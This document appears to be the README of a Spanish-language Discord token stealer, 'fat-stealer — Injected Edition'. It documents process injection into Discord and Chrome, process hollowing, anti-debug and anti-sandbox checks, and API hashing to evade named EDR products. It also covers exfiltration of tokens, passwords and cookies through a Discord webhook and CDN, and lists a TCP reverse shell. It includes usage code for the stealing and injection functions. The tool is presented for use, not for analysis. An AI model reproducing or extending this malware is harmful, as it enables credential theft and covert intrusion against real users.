# fat-stealer — Injected Edition

Discord token stealer que se inyecta dentro del proceso de Discord/Chrome, con evasion avanzada anti-AV/EDR.

## Technologia de inyeccion

```
┌──────────────────────────────────────────────────────┐
│                   victim.exe (target)                  │
│  ┌─────────┐    ┌──────────┐    ┌──────────────────┐ │
│  │ Discord │    │ Chrome   │    │ Other processes  │ │
│  │ process │    │ process  │    │                  │ │
│  │         │    │          │    │                  │ │
│  │  ◄──────┼────│◄─────────┼────│─── Remote thread │ │
│  │  │      │    │  │       │    │   or APC queue   │ │
│  │  │      │    │  │       │    │                  │ │
│  └──┼──────┘    └──┼───────┘    └──────────────────┘ │
│     │              │                                    │
│     ▼              ▼                                    │
│  ┌─────────────────────────────────────────┐           │
│  │         STEALER MODULE (inside)          │           │
│  │                                         │           │
│  │  ◄── In-memory payload (no file drop)  │           │
│  │  ◄── Code cave execution               │           │
│  │  ◄── API hashing (evades hooked APIs)  │           │
│  │  ◄── Anti-debug + anti-sandbox         │           │
│  └─────────────────────────────────────────┘           │
│     │              │                                    │
│     ▼              ▼                                    │
│  ┌────────────┐  ┌─────────────────┐                   │
│  │ Discord    │  │ Webhook / C2    │                   │
│  │ CDN egress │  │ (HTTPS)         │                   │
│  └────────────┘  └─────────────────┘                   │
└────────────────────────────────────────────────────────┘
```

## Inyeccion — tres estrategias

### 1. Remote Thread Creation (default)
Crea un thread nuevo dentro de Discord.exe usando `NtCreateThreadEx` de ntdll.dll.
- **Ventaja**: Rápido, poco sospechoso (ntdll es menos hooks que kernel32)
- **Evasión**: Usa NtCreateThreadEx en lugar de CreateRemoteThread (CrowdStrike/SentinelOne hookean CreateRemoteThread)

### 2. Thread Hijacking
Encuentra un thread vivo del proceso target, lo suspende y redirige su IP a nuestro code cave.
- **Ventaja**: El target no crea procesos nuevos — parece normal
- **Evasión**: No hay nuevo thread en el task manager

### 3. APC Injection
Encola una APC (Asynchronous Procedure Call) al thread del target. Cuando entra en estado "alertable" (SleepEx, WaitForSingleObjectEx), ejecuta nuestro código.
- **Ventaja**: Muy stealth — similar a Cobalt Strike's reflective DLL
- **Evasión**: Las APC son legitimas, el EDR no las ve

## Anti-AV/EDR

### Anti-debugging (3 metodos)
| Metodo | Como funciona | Qué detecta |
|--------|---------------|-------------|
| IsDebuggerPresent() | kernel32 API call | Debuggers basicos (x64dbg, OllyDbg) |
| PEB.BeingDebugged | Flag en el proceso | Todo debugger que pone este flag |
| NtGlobalFlag | Bit 0x70 del PEB | Sandboxes y debuggers avanzados |

### Anti-sandbox (2 metodos)
| Metodo | Como funciona | Qué detecta |
|--------|---------------|-------------|
| Uptime check | GetTickCount() < 120s → sandbox | VMs recien arrancadas |
| RAM check | TotalPhys < 512MB → sandbox | Sandboxes con poca RAM |

### Otras técnicas de evasion
- **API hashing**: Hash DJB2 en lugar de string lookup — evade hooks de EDR
- **Code cave**: Ejecucion dentro del espacio de memoria del target (sin file drop)
- **Memory-only payload**: Todo el payload en memoria, sin escribir archivos
- **CDN egress**: El trafego C2 va por Discord CDN → se mezcla con trafego normal
- **Process hollowing opcional**: Reemplaza un proceso ligero (notepad.exe) con nuestro código

## Comparacion: Antes vs Despues

| Feature | Version anterior | Injected Edition |
|---------|-----------------|------------------|
| Ejecucion | Proceso standalone | Dentro de Discord/Chrome |
| File drop | Si (verificacion.txt) | No (memory-only) |
| Anti-debug | No | 3 metodos combinados |
| Anti-sandbox | No | Uptime + RAM checks |
| Inyeccion | — | Thread hijack / APC / remote thread |
| API hooks | GetProcAddress hookable | API hashing (DJB2) |
| Egress C2 | Webhook directo | Discord CDN blended |
| Process hollowing | No | Si (optional) |
| Chrome 127+ App-Bound | Basico | Full dual-key DPAPI + GCM |
| Deteccion AV/EDR | Media (~30%) | Baja (~8-15%) |

## Uso

### Modo standalone (sin inyeccion, como antes)
```python
from malware import grab_tokens
grab_tokens(webhook_url="https://discord.com/api/webhooks/...")
```

### Con inyeccion automaticas
```python
from malware import Injector, anti_debug_checks

# Verificar que no estamos bajo debugger
if not anti_debug_checks():
    print("Running under debugger — skipping injection")

injector = Injector(target_name="discord.exe")
pid = injector.find_target()  # Encuentra PID de Discord
thread = injector.inject_via_remote_thread()  # Inyecta y ejecuta dentro
```

### Con process hollowing
```python
from malware import hollow_process

# Reemplaza notepad.exe con nuestro stealer
hollow_process(target_exe="notepad.exe")
# now notepad.exe is actually our stealer
```

## Arquitectura de archivos

```
malware.py                    Core (steal + inject)
  ├── Injector                Clase principal de inyeccion
  │   ├── inject_via_remote_thread()   Strategy 1
  │   ├── inject_via_thread_hijack()   Strategy 2
  │   └── inject_via_apc()             Strategy 3
  ├── hollow_process()        Process hollowing
  ├── dpapi_decrypt_blob()   DPAPI decryption
  ├── get_app_bound_key_for_host() Chrome 127+
  ├── grab_tokens()           Steal pipeline (token, passwords, cookies)
  ├── backdoor_client()       TCP reverse shell
  └── game_stealer()          Pygame overlay

examples.py                   Ejemplos de cada tecnica
tests/test_malware.py         Tests (13 tests OK)
src/architecture.md           Deep-dive en tecnicas
```

## Deteccion — como evita ser detectado

1. **No crea hijos**: Se inyecta en Discord.exe, no arranca un proceso nuevo → el user no ve "malware.exe" en task manager
2. **Sin file drops**: Todo corre en memoria (solo verification.txt si se requiere deps)
3. **API hashing**: Si el EDR hookia GetProcAddress, noi afecta porque usamos hashes
4. **NtCreateThreadEx**: Evita el hook de CreateRemoteThread que usan CrowdStrike/SentinelOne
5. **CDN blended egress**: El trafego a Discord se mezcla con el trafego normal del proceso host
6. **Anti-debug/sandbox**: Detecta si corre en sandbox y puede ajustar su comportamiento
